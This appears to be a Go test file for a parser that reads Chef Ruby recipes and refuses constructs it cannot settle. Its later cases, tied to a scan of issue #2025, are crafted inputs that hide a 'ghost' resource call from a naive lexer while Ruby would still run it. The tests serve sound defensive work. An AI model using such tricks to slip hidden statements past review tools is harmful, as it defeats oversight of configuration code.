// Copyright (c) The Conn3x Authors
// SPDX-License-Identifier: MPL-2.0

package ruby

import (
	"fmt"
	"runtime"
	"strings"
	"testing"
	"time"
)

// dump writes a File as one line per statement, each with its line number,
// so a test can say what the reader made of a file at a glance.
func dump(f File) string {
	var b strings.Builder
	stmts(&b, f.Stmts, "")
	for _, r := range f.Refused {
		fmt.Fprintf(&b, "REFUSED %d: %s\n", r.Line, r.Why)
	}
	return b.String()
}

func stmts(b *strings.Builder, ss []Stmt, indent string) {
	for _, s := range ss {
		fmt.Fprintf(b, "%s%d: ", indent, s.Line)
		switch s.Kind {
		case Call:
			fmt.Fprintf(b, "%s(%s)", s.Name, values(s.Args))
			if s.Block {
				b.WriteString(" do\n")
				stmts(b, s.Body, indent+"  ")
				fmt.Fprintf(b, "%send", indent)
			}
		case Assign:
			if s.Node {
				b.WriteString("node.")
			}
			fmt.Fprintf(b, "%s%s = %s", s.Name, keys(s.Path), value(s.Value))
		case If:
			for i, br := range s.Branches {
				if i > 0 {
					b.WriteString(indent)
				}
				switch c := br.Cond; {
				case c == nil:
					b.WriteString("else")
				case c.Subject != nil:
					fmt.Fprintf(b, "when %s in (%s)", value(*c.Subject), values(c.Values))
				case c.Not:
					fmt.Fprintf(b, "unless %s(%s)", c.Func, values(c.Values))
				case i > 0:
					fmt.Fprintf(b, "elsif %s(%s)", c.Func, values(c.Values))
				default:
					fmt.Fprintf(b, "if %s(%s)", c.Func, values(c.Values))
				}
				b.WriteString("\n")
				stmts(b, br.Body, indent+"  ")
			}
			fmt.Fprintf(b, "%send", indent)
		case Each:
			fmt.Fprintf(b, "%s.each do |%s|\n", value(s.Args[0]), s.Args[1].Str)
			stmts(b, s.Body, indent+"  ")
			fmt.Fprintf(b, "%send", indent)
		}
		b.WriteString("\n")
	}
}

func values(vs []Value) string {
	var out []string
	for _, v := range vs {
		out = append(out, value(v))
	}
	return strings.Join(out, ", ")
}

func keys(vs []Value) string {
	var b strings.Builder
	for _, v := range vs {
		fmt.Fprintf(&b, "[%s]", value(v))
	}
	return b.String()
}

func value(v Value) string {
	switch v.Kind {
	case String:
		if v.Parts == nil {
			return fmt.Sprintf("%q", v.Str)
		}
		var out []string
		for _, p := range v.Parts {
			out = append(out, value(p))
		}
		return "interp(" + strings.Join(out, " ") + ")"
	case Symbol:
		return ":" + v.Str
	case Int:
		return fmt.Sprintf("%d", v.Int)
	case Bool:
		return fmt.Sprint(v.Bool)
	case Nil:
		return "nil"
	case Array:
		return "[" + values(v.Items) + "]"
	case Hash:
		var out []string
		for i := range v.Keys {
			out = append(out, value(v.Keys[i])+" => "+value(v.Items[i]))
		}
		return "{" + strings.Join(out, ", ") + "}"
	case NodeRead:
		if v.Dig {
			return "node.dig(" + values(v.Path) + ")"
		}
		return "node" + keys(v.Path)
	case DataBag:
		return "data_bag_item(" + values(v.Items) + ")" + keys(v.Path)
	case Local:
		return "local(" + v.Str + ")"
	}
	return "?"
}

// TestRead holds one case per construct the reader takes, and one per
// way it refuses, with what each reads as.
func TestRead(t *testing.T) {
	for _, c := range readCases {
		t.Run(c.name, func(t *testing.T) {
			got := strings.TrimSuffix(dump(Read(c.src)), "\n")
			if got != c.want {
				t.Errorf("Read(%q):\ngot:\n%s\nwant:\n%s", c.src, got, c.want)
			}
		})
	}
}

// readCases are TestRead's, and FuzzRead's seeds.
var readCases = []struct{ name, src, want string }{
	// Resource calls, with and without blocks.
	{"call", "package 'nginx'\n", `1: package("nginx")`},
	{"call parens", "package('nginx')", `1: package("nginx")`},
	{"call no args", "foo\n", `1: foo()`},
	{"block", "template '/etc/x' do\n  source 'x.erb'\n  mode '0644'\nend\n",
		"1: template(\"/etc/x\") do\n  2: source(\"x.erb\")\n  3: mode(\"0644\")\nend"},
	{"block one line", "service 'x' do action :start end", "1: service(\"x\") do\n  1: action(:start)\nend"},
	{"empty block", "service 'x' do\nend", "1: service(\"x\") do\nend"},
	{"semicolons", "package 'a'; package 'b'", "1: package(\"a\")\n1: package(\"b\")"},
	{"comments", "# top\npackage 'a' # trailing\n=begin\npackage 'x'\n=end\npackage 'b'\n", "2: package(\"a\")\n6: package(\"b\")"},
	{"begin at start", "=begin\nx\n=end\npackage 'b'", `4: package("b")`},
	{"__END__", "package 'a'\n__END__\nanything } at all\n", `1: package("a")`},
	{"continued args", "notifies :restart,\n  'service[x]',\n  :delayed\n", `1: notifies(:restart, "service[x]", :delayed)`},
	{"backslash newline", "package \\\n  'a'", `1: package("a")`},

	// Literals.
	{"single quotes", `x 'a\'b\\c\d'`, `1: x("a'b\\c\\d")`},
	{"double quotes", `x "a\tb\n\"\\\#{x}#y"`, `1: x("a\tb\n\"\\#{x}#y")`},
	{"empty strings", `x '', ""`, `1: x("", "")`},
	{"symbols", "action [:enable, :start]", `1: action([:enable, :start])`},
	{"integers", "x 80, -1, 1_000, 0, 0644, 0_644, -0644", `1: x(80, -1, 1000, 0, 420, 420, -420)`},
	{"literals", "x true, false, nil", `1: x(true, false, nil)`},
	{"words", "package %w(git curl\n  vim)", `1: package(["git", "curl", "vim"])`},
	{"words brackets", "x %w[a (b) c], %w{d}", `1: x(["a", "(b)", "c"], ["d"])`},
	{"arrays", "x [1, [2, 'a'],\n  3,\n]", `1: x([1, [2, "a"], 3])`},
	{"hash rockets", "x({ 'a' => 1, :b => [2] })", `1: x({"a" => 1, :b => [2]})`},
	{"hash labels", "x({a: 1,\n  b: 'c'})", `1: x({:a => 1, :b => "c"})`},
	{"trailing pairs", "only_if 'cmd', user: 'app', 'cwd' => '/'", `1: only_if("cmd", {:user => "app", "cwd" => "/"})`},
	{"empty containers", "x [], {}", "1: x([], {})"},

	// Node reads.
	{"node read", "x node['nginx']['port']", `1: x(node["nginx"]["port"])`},
	{"node symbols", "x node[:nginx][:port]", `1: x(node[:nginx][:port])`},
	{"node dig", "x node.dig('a', :b)", `1: x(node.dig("a", :b))`},
	{"interpolation", `x "#{node['a']}/bin and #{node[:b]}"`, `1: x(interp(node["a"] "/bin and " node[:b]))`},
	{"variables", "variables(workers: node['nginx']['workers'])", `1: variables({:workers => node["nginx"]["workers"]})`},

	// Notifications and guards are calls like any other.
	{"notifies", "service 'x' do\n  notifies :restart, 'service[nginx]', :delayed\n  subscribes :reload, 'template[/x]'\nend",
		"1: service(\"x\") do\n  2: notifies(:restart, \"service[nginx]\", :delayed)\n  3: subscribes(:reload, \"template[/x]\")\nend"},
	{"string guards", "execute 'x' do\n  not_if 'test -f /x'\n  only_if 'cmd', user: 'app'\nend",
		"1: execute(\"x\") do\n  2: not_if(\"test -f /x\")\n  3: only_if(\"cmd\", {:user => \"app\"})\nend"},

	// Includes and metadata.rb are calls too.
	{"include", "include_recipe 'nginx::conf'", `1: include_recipe("nginx::conf")`},
	{"metadata", "name 'nginx'\nversion '1.2.0'\ndepends 'apt', '>= 7.0'\n", "1: name(\"nginx\")\n2: version(\"1.2.0\")\n3: depends(\"apt\", \">= 7.0\")"},
	{"role", "run_list 'recipe[a]', 'role[b]'\ndefault_attributes 'a' => { 'b' => 1 }\nenv_run_lists 'prod' => ['recipe[a]']",
		"1: run_list(\"recipe[a]\", \"role[b]\")\n2: default_attributes({\"a\" => {\"b\" => 1}})\n3: env_run_lists({\"prod\" => [\"recipe[a]\"]})"},

	// Platform branches.
	{"if", "if platform_family?('debian')\n  package 'a'\nend", "1: if platform_family?(\"debian\")\n  2: package(\"a\")\nend"},
	{"if elsif else", "if platform_family?('debian', 'ubuntu') then package 'a'\nelsif platform?('rocky')\n  package 'b'\nelse\n  package 'c'\nend",
		"1: if platform_family?(\"debian\", \"ubuntu\")\n  1: package(\"a\")\nelsif platform?(\"rocky\")\n  3: package(\"b\")\nelse\n  5: package(\"c\")\nend"},
	{"unless", "unless platform? 'ubuntu'\n  package 'a'\nelse\n  package 'b'\nend", "1: unless platform?(\"ubuntu\")\n  2: package(\"a\")\nelse\n  4: package(\"b\")\nend"},
	{"case", "case node['platform_family']\nwhen 'rhel', 'fedora'\n  package 'a'\nwhen 'debian' then package 'b'\nelse\n  package 'c'\nend",
		"1: when node[\"platform_family\"] in (\"rhel\", \"fedora\")\n  3: package(\"a\")\nwhen node[\"platform_family\"] in (\"debian\")\n  4: package(\"b\")\nelse\n  6: package(\"c\")\nend"},
	{"nested if", "if platform?('a')\n  if platform?('b')\n    package 'x'\n  end\nend", "1: if platform?(\"a\")\n  2: if platform?(\"b\")\n    3: package(\"x\")\n  end\nend"},

	// Attributes.
	{"attribute file", "default['nginx']['port'] = 80\nforce_default[:a] = 'b'\nnormal['a'] = []\noverride['a']['b'] =\n  node['c']\nforce_override['x'] = { 'y' => true }",
		"1: default[\"nginx\"][\"port\"] = 80\n2: force_default[:a] = \"b\"\n3: normal[\"a\"] = []\n4: override[\"a\"][\"b\"] = node[\"c\"]\n6: force_override[\"x\"] = {\"y\" => true}"},
	{"recipe attribute", "node.default['x']['y'] = 'z'", `1: node.default["x"]["y"] = "z"`},
	{"data bag", "x data_bag_item('users', 'deploy')['shell']", `1: x(data_bag_item("users", "deploy")["shell"])`},
	{"whole data bag item", "x data_bag_item('users', 'deploy')", `1: x(data_bag_item("users", "deploy"))`},
	{"data bag by attribute", "x data_bag_item(node['b'], \"i#{node['i']}\")[:k]", `1: x(data_bag_item(node["b"], interp("i" node["i"]))[:k])`},

	// Inside a block, what the reader can't settle refuses that
	// statement, naming it, and the rest reads on.
	{"block guard", "file '/x' do\n  not_if { ::File.exist?('/x') }\n  mode '0644'\nend",
		"1: file(\"/x\") do\n  3: mode(\"0644\")\nend\nREFUSED 2: passes not_if a { } block, which is Ruby the converter doesn't run"},
	{"lazy", "file '/x' do\n  content lazy { 'x' }\nend", "1: file(\"/x\") do\nend\nREFUSED 2: reads lazy, a local variable or method call"},
	{"local in block", "file '/x' do\n  owner user\nend", "1: file(\"/x\") do\nend\nREFUSED 2: reads user, a local variable or method call"},
	{"ruby_block", "ruby_block 'x' do\n  block do\n    puts 'hi'\n  end\n  action :run\nend",
		"REFUSED 2: passes block a do block, which is Ruby the converter doesn't run\nREFUSED 2: has Ruby's do in a resource's block, so the reader can't tell where the block ends"},
	{"heredoc in block", "bash 'x' do\n  code <<-EOH\n    end; do if '\n  EOH\n  user 'root'\nend",
		"1: bash(\"x\") do\n  2: code(\"    end; do if '\\n\")\n  5: user(\"root\")\nend"},
	{"squiggly heredoc", "bash 'x' do\n  code <<~'EOH'\n    \"\n    EOH\nend", "1: bash(\"x\") do\n  2: code(\"\\\"\\n\")\nend"},
	// Ruby takes off the fewest leading spaces of a line with more on it,
	// and from a line of only spaces as many as it has.
	{"squiggly dedent", "x <<~EOH\n    a\n\n  \n        \n      b\n  EOH\n", "1: x(\"a\\n\\n\\n    \\n  b\\n\")"},
	{"squiggly only spaces", "x <<~EOH\n   \nEOH\n", "1: x(\"   \\n\")"},
	{"squiggly empty", "x <<~EOH\nEOH\n", "1: x(\"\")"},
	{"squiggly escapes", "x <<~EOH\n    \\ta\\n\n      \\\\b \"c\" 'd'\n  EOH\n", "1: x(\"\\ta\\n\\n  \\\\b \\\"c\\\" 'd'\\n\")"},
	{"squiggly raw", "x <<~'EOH'\n    a\\n\\\\\n      b\n  EOH\n", "1: x(\"a\\\\n\\\\\\\\\\n  b\\n\")"},
	{"dash heredoc keeps indentation", "x <<-\"EOH\"\n  a\\tb\n    EOH\n", "1: x(\"  a\\tb\\n\")"},
	{"plain heredoc indented end", "x <<EOH\n  a\n  EOH\nEOH\n", "1: x(\"  a\\n  EOH\\n\")"},
	{"heredoc then property", "bash 'x' do\n  code <<-EOH # the script\n    echo ${HOME} %{x}\n  EOH\n  user 'root'\nend\n", "1: bash(\"x\") do\n  2: code(\"    echo ${HOME} %{x}\\n\")\n  5: user(\"root\")\nend"},
	{"squiggly tab", "x <<~EOH\n\ta\n  EOH\n", "REFUSED 1: has a <<~ heredoc indented with a tab or the like"},
	{"squiggly tab after spaces", "x <<~EOH\n  a\n \t b\n  EOH\n", "REFUSED 1: has a <<~ heredoc indented with a tab or the like"},
	{"heredoc CR", "x <<-EOH\r\n  a\r\n  EOH\r\n", "REFUSED 1: has a heredoc whose EOH never comes"},
	{"heredoc empty name", "x <<''\n\nend\n", "REFUSED 1: has a heredoc whose name isn't a plain word"},
	{"heredoc spaced name", "x <<-'E O'\n  a\n  E O\n", "REFUSED 1: has a heredoc whose name isn't a plain word"},
	{"heredoc CR end", "x <<-EOH\n  a\n  EOH\r\nEOH\n", "REFUSED 3: has a carriage return in a heredoc"},
	{"heredoc ivar", "x <<-EOH\n  #@a\n  EOH\n", "REFUSED 2: has a heredoc whose body interpolates, with #{ }, #@ or #$, or ends a line with \\"},
	{"heredoc gvar", "x <<-EOH\n  #$a\n  EOH\n", "REFUSED 2: has a heredoc whose body interpolates, with #{ }, #@ or #$, or ends a line with \\"},
	{"heredoc unknown escape", "x <<-EOH\n  \\q\n  EOH\n", "REFUSED 1: has the escape \\q in a heredoc"},
	{"quoted heredoc ivar", "x <<-'EOH'\n  #@a #{b} \\q\n  EOH\n", "1: x(\"  #@a #{b} \\\\q\\n\")"},
	{"if in block", "file '/x' do\n  if platform?('a')\n    mode '0644'\n  end\n  owner 'root'\nend",
		"REFUSED 2: uses Ruby's if\nREFUSED 2: has Ruby's if in a resource's block, so the reader can't tell where the block ends"},
	{"modifier in block", "file '/x' do\n  mode '0644' if platform?('a')\nend", "REFUSED 2: has `if` after the statement\nREFUSED 2: has Ruby's if in a resource's block, so the reader can't tell where the block ends"},
	{"if end in block", "a''do if end\na''end", "REFUSED 1: uses Ruby's if\nREFUSED 1: has Ruby's if in a resource's block, so the reader can't tell where the block ends"},
	{"method on value", "file '/x' do\n  content ['a'].join(',')\nend", "1: file(\"/x\") do\nend\nREFUSED 2: has `.` after the statement"},
	{"interpolated local", "file \"/x\" do\n  path \"#{dir}/x\"\nend", "1: file(\"/x\") do\nend\nREFUSED 2: interpolates something other than a node attribute in a string"},
	{"escape", "x \"\\u00e9\"", "REFUSED 1: has the escape \\u in a string"},
	{"ivar interpolation", "x \"#@x\"", "REFUSED 1: interpolates @ in a string"},
	{"float", "x 1.5", "REFUSED 1: has the number 1.5; the reader takes decimal and 0-prefixed octal integers"},
	{"bad octal", "x 08", "REFUSED 1: has the number 08; the reader takes decimal and 0-prefixed octal integers"},
	{"hex", "x 0x1F", "REFUSED 1: has the number 0x1F; the reader takes decimal and 0-prefixed octal integers"},
	{"too large", "x 99999999999999999999", "REFUSED 1: has the number 99999999999999999999, which is too large"},
	{"modifier if", "package 'a' if platform?('b')\npackage 'c'", "2: package(\"c\")\nREFUSED 1: has `if` after the statement"},
	{"node method", "x node.run_state", "REFUSED 1: calls node.run_state"},
	{"node set", "node.set['a'] = 1", "REFUSED 1: calls .set on `node`"},
	{"or-assign", "default['a'] ||= 1", "REFUSED 1: has `||=` after default[...], not ="},
	{"attr by variable", "default[x] = 1", "REFUSED 1: reads x, a local variable or method call"},
	{"encrypted bag", "x data_bag_item('a', 'b', secret)", "REFUSED 1: reads secret, a local variable or method call"},
	{"bag by symbol", "x data_bag_item(:a, 'b')", "REFUSED 1: names a data bag or item with something other than a string or node attribute"},
	{"bag 3 args", "x data_bag_item('a', 'b', 'c')", "REFUSED 1: calls data_bag_item with 3 arguments; a plain item takes 2"},
	{"space paren", "package ('a')", "REFUSED 1: puts a space between package and ("},
	{"block args", "x 'a' do |r|\n  y 1\nend\npackage 'b'", "4: package(\"b\")\nREFUSED 1: passes x a block that takes arguments"},
	{"positional after pairs", "x a: 1, 2", "REFUSED 1: passes an argument after k: v pairs"},
	{"quoted symbol", "x :\"a\"", "REFUSED 1: has a quoted symbol"},
	{"percent q", "x %q(a)", "REFUSED 1: has a %q literal"},
	{"words backslash", `x %w(a\ b)`, "REFUSED 1: has a %w literal with a backslash"},
	{"backquotes", "x `ls`", "REFUSED 1: runs a shell command in backquotes"},

	// Outside a block, what the reader can't settle refuses the file,
	// and the statements around it still read, to be counted.
	{"local var", "pkgs = %w(a b)\npackage 'c'", "REFUSED 1: assigns the local variable pkgs"},
	// Loops over a literal list, whose variable is a Local in the body.
	{"each", "%w(git curl).each do |p|\n  package p\nend\npackage 'c'", "1: [\"git\", \"curl\"].each do |p|\n  2: package(local(p))\nend\n4: package(\"c\")"},
	{"each list", "['a',\n 1].each do |x|\n  file \"/t/#{x}\" do\n    content x\n  end\nend", "2: [\"a\", 1].each do |x|\n  3: file(interp(\"/t/\" local(x))) do\n    4: content(local(x))\n  end\nend"},
	{"each node", "%w(a).each do |x|\n  package node['p'][x]\nend", "1: [\"a\"].each do |x|\nend\nREFUSED 2: reads an attribute by `x`, not a plain string or symbol"},
	{"each nested", "%w(a).each do |x|\n  %w(b).each do |y|\n    package y\n  end\nend", "1: [\"a\"].each do |x|\n  2: [\"b\"].each do |y|\n    3: package(local(y))\n  end\nend\nREFUSED 2: has a loop in a loop"},
	{"each nested then outer", "%w(a).each do |x|\n  %w(b).each do |y|\n    package y\n  end\n  package x\nend", "1: [\"a\"].each do |x|\n  2: [\"b\"].each do |y|\n    3: package(local(y))\n  end\n  5: package(local(x))\nend\nREFUSED 2: has a loop in a loop"},
	{"each nested reads outer", "%w(a).each do |x|\n  %w(b).each do |y|\n    package x\n  end\nend", "1: [\"a\"].each do |x|\n  2: [\"b\"].each do |y|\n    3: package(local(x))\n  end\nend\nREFUSED 2: has a loop in a loop"},
	{"each hash", "[{ 'a' => 1 }].each do |x|\n  package x\nend", "1: [{\"a\" => 1}].each do |x|\n  2: package(local(x))\nend\nREFUSED 1: loops over other than literal text and integers"},
	{"each read", "[node['a']].each do |x|\n  package x\nend", "1: [node[\"a\"]].each do |x|\n  2: package(local(x))\nend\nREFUSED 1: loops over other than literal text and integers"},
	{"each over node", "node['a'].each do |x|\n  package x\nend\npackage 'c'", "1: node[\"a\"].each do |x|\n  2: package(local(x))\nend\n4: package(\"c\")\nREFUSED 1: loops over an attribute, not a literal list"},
	{"each two params", "%w(a).each do |x, y|\n  package x\nend", "REFUSED 1: has `|`, as a block's parameters or an or, which can make local variables"},
	{"each node param", "%w(a).each do |node|\n  package node\nend", "REFUSED 1: names a loop's variable node"},
	{"each var statement", "%w(a).each do |x|\n  x 'y'\nend", "1: [\"a\"].each do |x|\nend\nREFUSED 2: calls the loop's variable x"},
	{"each var method", "%w(a).each do |x|\n  package x.upcase\nend", "1: [\"a\"].each do |x|\nend\nREFUSED 2: has `.` after the statement"},
	{"each var index", "%w(a).each do |x|\n  package x [0]\nend", "1: [\"a\"].each do |x|\nend\nREFUSED 2: has `[` after the statement"},
	{"each var percent", "%w(a).each do |x|\n  package x %w(b)\nend", "REFUSED 2: has `%`, which Ruby reads as an operator or a string by what's before it"},
	{"each var after", "%w(a).each do |x|\n  package x\nend\npackage x", "1: [\"a\"].each do |x|\n  2: package(local(x))\nend\nREFUSED 4: reads x, a local variable or method call"},
	{"each_with_index", "%w(a).each_with_index do |x|\n  package x\nend", "REFUSED 1: calls .each_with_index on a %w list"},
	{"each braces", "%w(a).each { |x| package x }", "REFUSED 1: has `|`, as a block's parameters or an or, which can make local variables"},
	{"each no params", "%w(git curl).each do\n  package 'x'\nend\npackage 'c'", "4: package(\"c\")\nREFUSED 1: calls .each on a %w list"},
	{"node statement", "node['users'].clear\npackage 'c'", "2: package(\"c\")\nREFUSED 1: uses node[...] as a statement, not a value"},
	{"run_action", "package 'a' do\n  action :nothing\nend.run_action(:install)\npackage 'c'", "4: package(\"c\")\nREFUSED 3: has `.` after the statement"},
	{"search", "search(:node, 'role:web').first\npackage 'c'", "2: package(\"c\")\nREFUSED 1: has `.` after the statement"},
	{"constant", "Chef::Log.info('x')\npackage 'c'", "2: package(\"c\")\nREFUSED 1: uses the Ruby constant Chef"},
	{"def", "def x\n  1\nend\npackage 'c'", "REFUSED 1: uses Ruby's def, which can make local variables"},
	{"begin", "begin\n  1\nend\npackage 'c'", "4: package(\"c\")\nREFUSED 1: uses Ruby's begin"},
	{"while do", "while x do\n  y\nend\npackage 'c'", "4: package(\"c\")\nREFUSED 1: uses Ruby's while"},
	{"other test", "if node['a'] == 'b'\n  package 'x'\nend\npackage 'c'", "4: package(\"c\")\nREFUSED 1: tests `node`; the reader takes platform_family?, platform? and case on a node attribute"},
	{"and test", "if platform?('a') && platform?('b')\n  package 'x'\nend", "REFUSED 1: has `&&` after its test"},
	{"refusal in branch", "if platform?('a')\n  Chef::Log.warn('x')\n  package 'b'\nend", "1: if platform?(\"a\")\n  3: package(\"b\")\nend\nREFUSED 2: uses the Ruby constant Chef"},
	{"case on local", "case x\nwhen 'a'\nend", "REFUSED 1: has a case on `x`; the reader takes a case on a node attribute"},
	{"case regexp", "case node['a']\nwhen /x/\n  package 'y'\nend\npackage 'c'", "REFUSED 2: has a regular expression"},
	{"regexp after match", "y =~ /'/\npackage 'c'", "REFUSED 1: has a regular expression"},
	{"heredoc top", "x <<-EOH\nend end\nEOH\npackage 'c'", "1: x(\"end end\\n\")\n4: package(\"c\")"},
	{"plain heredoc", "x <<EOH\nend end\nEOH\npackage 'c'", "1: x(\"end end\\n\")\n4: package(\"c\")"},
	{"two heredocs", "x <<-A, <<-B\nend\n  A\n'\n  B\npackage 'c'", "REFUSED 1: has code after a heredoc's <<-A on its line"},
	{"stray end", "package 'a'\nend\npackage 'b'", "1: package(\"a\")\nREFUSED 2: has `end` with nothing open"},

	// What stops the reader.
	{"no end", "package 'a' do\n  action :x\n", "REFUSED 1: has a do with no end; the end of the file comes first"},
	{"if no end", "if platform?('a')\n  package 'x'\n", "REFUSED 1: has an if with no end; the end of the file comes first"},
	{"unclosed string", "package 'a\n", "REFUSED 1: has a string that doesn't close"},
	{"unclosed heredoc", "x <<-EOH\nfoo\n", "REFUSED 1: has a heredoc whose EOH never comes"},
	{"unclosed interp", `x "#{node['a']`, "REFUSED 1: has a #{ that doesn't close"},
	{"unclosed begin", "=begin\nx", "REFUSED 1: has an =begin with no =end"},
	{"unclosed bracket in skip", "Chef [\npackage 'a'\n", "REFUSED 1: uses the Ruby constant Chef\nREFUSED 3: has a block or bracket that doesn't close"},
	{"byte order mark", "\ufeffpackage 'a'", "REFUSED 1: starts with a byte order mark"},
	{"not begin", "=beginning\n", "REFUSED 1: assigns with ="},
	// What the Fable scan of #2025 found: Ruby the lexer could read out
	// of step with Ruby, so a call it reads isn't one Ruby runs. Each is
	// now read as Ruby reads it, or refuses the file.
	{"begin after end", "file 'x' do\n=begin\n=end\n=begin\nend\nend\npackage 'ghost'\nfile 'y' do\n  foo(\n=end\nend\n", "1: file(\"x\") do\nend"},
	{"__END__ first", "__END__\npackage 'ghost'\n", ""},
	{"__END__ CRLF", "package 'a'\r\n__END__\r\npackage 'ghost'\r\n", `1: package("a")`},
	{"__END__ space", "package 'a'\n__END__ \npackage 'b'\n", "1: package(\"a\")\n2: __END__()\n3: package(\"b\")"},
	{"__END__ after heredoc", "file 'x' do\n  content <<EOS; end\nEOS\n__END__\npackage 'ghost'\n", "REFUSED 2: has code after a heredoc's <<EOS on its line"},
	{"__END__ after dash heredoc", "file 'x' do\n  content <<-EOS; end\nEOS\n__END__\npackage 'ghost'\n", "REFUSED 2: has code after a heredoc's <<-EOS on its line"},
	{"__END__ after heredoc body", "file 'x' do\n  content <<-EOS\n  EOS\n__END__\npackage 'ghost'\n", "REFUSED 1: has a do with no end; the end of the file comes first"},
	{"begin after heredoc body", "file 'x' do\n  content <<-EOS\n  EOS\n=begin\nend\n=end\nend\n", "1: file(\"x\") do\n  2: content(\"\")\nend"},
	{"heredoc continued", "file 'x' do\n  content <<-EOS \\\n; end; package 'ghost'; file 'y' do\nEOS\nend\n", "REFUSED 2: has code after a heredoc's <<-EOS on its line"},
	{"heredoc then string", "file 'x' do\n  content <<-EOS, '\nEOS\n'\nend\n", "REFUSED 2: has code after a heredoc's <<-EOS on its line"},
	{"heredoc interpolation", "file 'x' do\n  content <<-EOS\n#{'\nEOS\n'}\nEOS\nend\npackage 'ghost'\n", "REFUSED 3: has a heredoc whose body interpolates, with #{ }, #@ or #$, or ends a line with \\"},
	{"heredoc quoted body", "file 'x' do\n  content <<~'EOS'\n#{'\nEOS\nend\n", "1: file(\"x\") do\n  2: content(\"#{'\\n\")\nend"},
	{"heredoc in interpolation", "x \"#{<<-A}\"\nA\n", "REFUSED 1: has a heredoc inside a #{ }"},
	{"percent Q", "file 'x' do\n  content %Q(#{\")\"})\nend\n", "REFUSED 2: has a %Q literal"},
	{"regexp interpolation", "file 'x' do\n  content /#{\"/\"}/\nend\n", "REFUSED 2: has a regular expression"},
	{"char quote", "x ?'or 1\npackage 'ghost'\n'\n", "REFUSED 1: has `?`, which Ruby reads as an operator or a character by what's before it"},
	{"char literal", "x ?a\n", "REFUSED 1: has a character literal"},
	{"char control", "x ?\\C-'\npackage 'ghost'\n'\n", "REFUSED 1: has `?`, which Ruby reads as an operator or a character by what's before it"},
	{"char line start", "x(\n?'\n)\npackage 'ghost'\n'\n", "REFUSED 2: has a character literal"},
	{"block local division", "file 'x' do\n  v = 4\n  y v /'/\nend\npackage \"ghost\"\nfile \"y\" do\n  c '\n# '\nend\n", "REFUSED 2: assigns the local variable v"},
	{"words after end", "x 'a' do\nend %w(')\npackage 'ghost'\n'\n", "REFUSED 2: has `%`, which Ruby reads as an operator or a string by what's before it"},
	{"constant heredoc", "Foo <<-EOS\npackage 'ghost'\nEOS\n", "REFUSED 1: has `<<`, which Ruby reads as an operator or a heredoc by what's before it"},
	{"return if", "x 'a' do\n  return if platform?('b')\n  y 1\nend\npackage 'c'\n", "REFUSED 2: uses Ruby's return\nREFUSED 2: has Ruby's if in a resource's block, so the reader can't tell where the block ends"},
	{"NUL", "package 'a'\x00package 'ghost'\n", "REFUSED 1: has a NUL, ^D or ^Z byte, where Ruby stops reading"},
	{"control Z", "package 'a'\npackage 'b'\x1a\n", "REFUSED 2: has a NUL, ^D or ^Z byte, where Ruby stops reading"},
	{"invalid UTF-8", "package '\xff'\n", "REFUSED 1: isn't valid UTF-8"},
	{"stray character", "package 'a'\n\x01\npackage 'b'\n", "REFUSED 2: has the character \"\\x01\", which Ruby doesn't take there"},
	{"stray backslash", "package \\ 'a'\n", "REFUSED 1: has the character \"\\\\\", which Ruby doesn't take there"},
	{"non-ASCII constant", "Ꝗ\npackage 'a'\n", "2: package(\"a\")\nREFUSED 1: has the non-ASCII name Ꝗ"},
	{"non-ASCII in block", "file 'x' do\n  owner é\nend\n", "1: file(\"x\") do\nend\nREFUSED 2: has the non-ASCII name é"},
	{"global", "file 'x' do\n  owner $user\nend\n", "REFUSED 2: reads the variable $user"},
	{"special global", "x $'\npackage 'ghost'\n'\n", "REFUSED 1: reads the variable $'"},
	{"dollar newline", "a''do$\n\na''end", "REFUSED 1: reads the variable $"},
	{"call continues", "a'0'do c.#00\na0#0\nend\n", "1: a(\"0\") do\nend\nREFUSED 1: calls .a0 on `c`"},
	{"operator continues", "file 'x' do\n  mode 1 +\n  owner 'ghost'\nend\n", "1: file(\"x\") do\nend\nREFUSED 2: has `+` after the statement"},
	{"leading dot", "package 'a'\n# c\n\n  .run_action(:install)\n", "REFUSED 4: starts a line with . or &., which Ruby joins to the statement before"},
	{"range not leading dot", "x [1,\n..2]\n", "REFUSED 2: has `..` where a value goes"},
	{"line break before comma", "a [0\n,]", "REFUSED 2: has `,` in a [ ] list"},
	{"line break before bracket", "a [0\n]\nb({a: 1\n})", "1: a([0])\n3: b({:a => 1})"},
	{"mismatched brackets", "a''do(A{))\na''end", "REFUSED 1: starts with `(`\nREFUSED 1: has `)` where `}` closes"},
	{"method named <<", "a''do .<<-EOH\n\"\nEOH\na''end", "REFUSED 1: has `<<`, which Ruby reads as an operator or a heredoc by what's before it"},
	{"keyword method", "file 'x' do\n  y.end\n  mode 1\nend\n", "REFUSED 2: calls a method named end"},
	{"test on two lines", "if platform?(\n'a')\n  package 'b'\nend", "1: if platform?(\"a\")\n  3: package(\"b\")\nend"},
	{"heredoc after non-command", "a''do ''a <<-EOH\n\"\nEOH\na''end", "REFUSED 1: has `<<`, which Ruby reads as an operator or a heredoc by what's before it"},
	// The Fable re-scan of #2025: each smuggled a call past the reader.
	{"dollar in string", "package 'a' do\n  action \"#$\"\nend\npackage 'ghost'\npackage 'b' do\n  action \"#$\"\nend\n", "REFUSED 2: interpolates $ in a string"},
	{"at in symbol", "x :\"#@\"\npackage 'ghost'\n", "REFUSED 1: interpolates @ in a string"},
	{"heredoc form feed", "package 'a' do\n  content <<~EOH\n\fEOH\n  action '\n  EOH\nend\npackage \"ghost\"\npackage \"b\" do\n  content <<~EOH\n'\n  EOH\nend\n", "1: package(\"a\") do\n  2: content(\"\")\n  4: action(\"\\n  EOH\\nend\\npackage \\\"ghost\\\"\\npackage \\\"b\\\" do\\n  content <<~EOH\\n\")\nend\nREFUSED 11: uses the Ruby constant EOH"},
	{"heredoc trailing space", "x <<-EOH\nEOH \nEOH\npackage 'a'\n", "1: x(\"EOH \\n\")\n4: package(\"a\")"},
	{"number do", "package 'a' do\n  action 1do\n  action 1do\nend\npackage 'ghost'\npackage 'b' do\n  action 1end\n  action 1end\nend\n", "REFUSED 2: has the number 1do; the reader takes decimal and 0-prefixed octal integers"},
	{"number rescue", "version 1rescue\npackage 'ghost'\n", "REFUSED 1: has the number 1rescue; the reader takes decimal and 0-prefixed octal integers"},
	{"alias", "alias foo bar\npackage 'a'\n", "REFUSED 1: uses Ruby's alias, which renames methods"},
	{"undef", "undef foo\npackage 'a'\n", "REFUSED 1: uses Ruby's undef, which removes methods"},
	{"numbered parameter", "package 'a' do\n_1\nend\npackage 'b'\n", "REFUSED 2: uses _1, which Ruby reads as a block's parameter"},
